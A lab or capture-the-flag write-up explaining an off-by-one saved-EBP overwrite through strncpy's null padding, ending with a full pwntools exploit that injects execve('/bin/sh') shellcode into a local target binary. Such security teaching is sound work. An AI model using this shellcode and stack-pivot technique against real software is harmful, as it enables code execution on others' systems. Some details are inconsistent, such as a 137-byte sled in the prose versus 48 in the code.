## Description
main passes argv[1] and atoi(argv[2]) to start, which passes them to copy. 

strncpy returns the result in EAX, so at any point after the strncpy, we have a pointer to our payload in EAX. What exactly can we do with that though? t
Okay, so here we basically pass an input string, which can only be up to 512 bytes, but then we can pass an integer that is unchecked. 

The copy function will basically strncpy(buf, input, n), where we control n, we control the input string, and buf is a 512 byte stack buffer. 

Looking at `man strncpy`, I see that strncpy will pad the destination with trailing null bytes. So we can write up to 511 bytes, and an arbitrary amount of null terminators after that. The problem is, if we are passing some n that is greater than the actual payload size, we can’t really manipulate the EBP value apart from setting it to zero, and same goes for the return address.

So we have the ability to overwrite perhaps just the first byte of the EBP if we use the null termination thing to just set it to 0. That would make it so the new stack would actually be somewhere inside the buffer, since we are manipulating the least significant byte. 

if we pass a full 511 byte payload, and set the value of n to be 517, then that’s just enough to overwrite the LSB of the saved EBP. So when the LEAVE instruction gets executed, we will actually move our base pointer up instead of down. The challenge is figuring out how to structure our payload so that we can the redirect execution. 

with this size payload, we get this as the memory address of start of buf: `0xffffd9dc`

Some quick validation to figure out where the EBP will be adjusted to after we zero out its byte
```
before strncpy: EBP  0xffffdbe0 —▸ 0xffffdbf0 —▸ 0xffffdc08 ◂— 0
after strncpy: EBP  0xffffdbe0 —▸ 0xffffdb00 ◂— 0x90909090
```
Nice, so it’s somewhere inside our payload now. we just need to set it up to have a fake stack, and the right return address. Some quick pointer math: 

0xffffdb00 - 0xffffd9dc = 292

So the controlled EBP value will point 292 bytes into the buffer start. Now let’s see what happens after, going into the return sequence. 

```
; inside vuln
LEAVE ; will zero out the last byte of EBP, so it now points to the value at payload+292
RET ; we don’t control ESP yet, so this RET goes back to start

; … the instructions that get executed here <start+?> don’t really matter
 LEAVE ; this leave will move the ESP to EBP, so it will point to the value at payload+292, then it will pop EBP, so ESP will then point to payload+296. 
 RET	; we have control ESP, so we will return to whatever address is in payload+296 
```

Payload Structure: 

```
[some bytes of NOPS][shellcode][more padding to reach 292 bytes][fake EBP value][shellcode start address][more padding until we reach 511 bytes]
```

We have plenty of space since we can write 511 bytes, so we can have our shellcode somewhere in the padding section at the beginning, or somewhere at the end. The execve shellcode is only 47 bytes. So I am going to write a large nopsled of 137 bytes, then add the shellcode, then pad until we write the addresses. We also don’t have to actually pad until we reach 511 bytes, but since it will affect the stack addresses, for convenience I will just pad it to 511. I’m putting the shellcode at the beginning because then for our return address, we can just reuse our buf pointer.

## Exploit

```
#!/usr/bin/env python3

from pwn import *

context.update(arch='i386', os='linux')
shellcode = '''
    /* execve(path='/bin///sh', argv=['sh'], envp=0) */
    /* push '/bin///sh\x00' */
    push 0x68
    push 0x732f2f2f
    push 0x6e69622f
    mov ebx, esp
    /* push argument array ['sh\x00'] */
    /* push 'sh\x00\x00' */
    push 0x1010101
    xor dword ptr [esp], 0x1016972
    xor ecx, ecx
    push ecx /* null terminate */
    push 4
    pop ecx
    add ecx, esp
    push ecx /* 'sh\x00' */
    mov ecx, esp
    xor edx, edx
    /* call execve() */
    push 0x4b /* 0xb */
    pop eax
    xor eax, 0x40
    int 0x80
'''
bufstart = 0xffffd9dc
payload = b'\x90'*48
payload += asm(shellcode)
payload += b'\x90'*(292-len(payload))
payload += p32(0xdeadbeef)# fake EBP
payload += p32(bufstart)# fake EBP
payload += p32(bufstart)# fake EBP
payload += p32(bufstart)# fake EBP
payload += p32(bufstart)# fake EBP
payload += b'\x90'*(511-len(payload)) # padding to fill buffer
print(f"[*] Payload (execve /bin/sh): ")
print(payload)
print(f"[*] Size = {len(payload)} ({hex(len(payload))})")
print(f"[*] Shellcode is only = {len(asm(shellcode))} ({hex(len(asm(shellcode)))})")

env = {}
p = process(['/home/lab03/man-strncpy/target', payload, f'517'], env=env)

p.interactive()

```
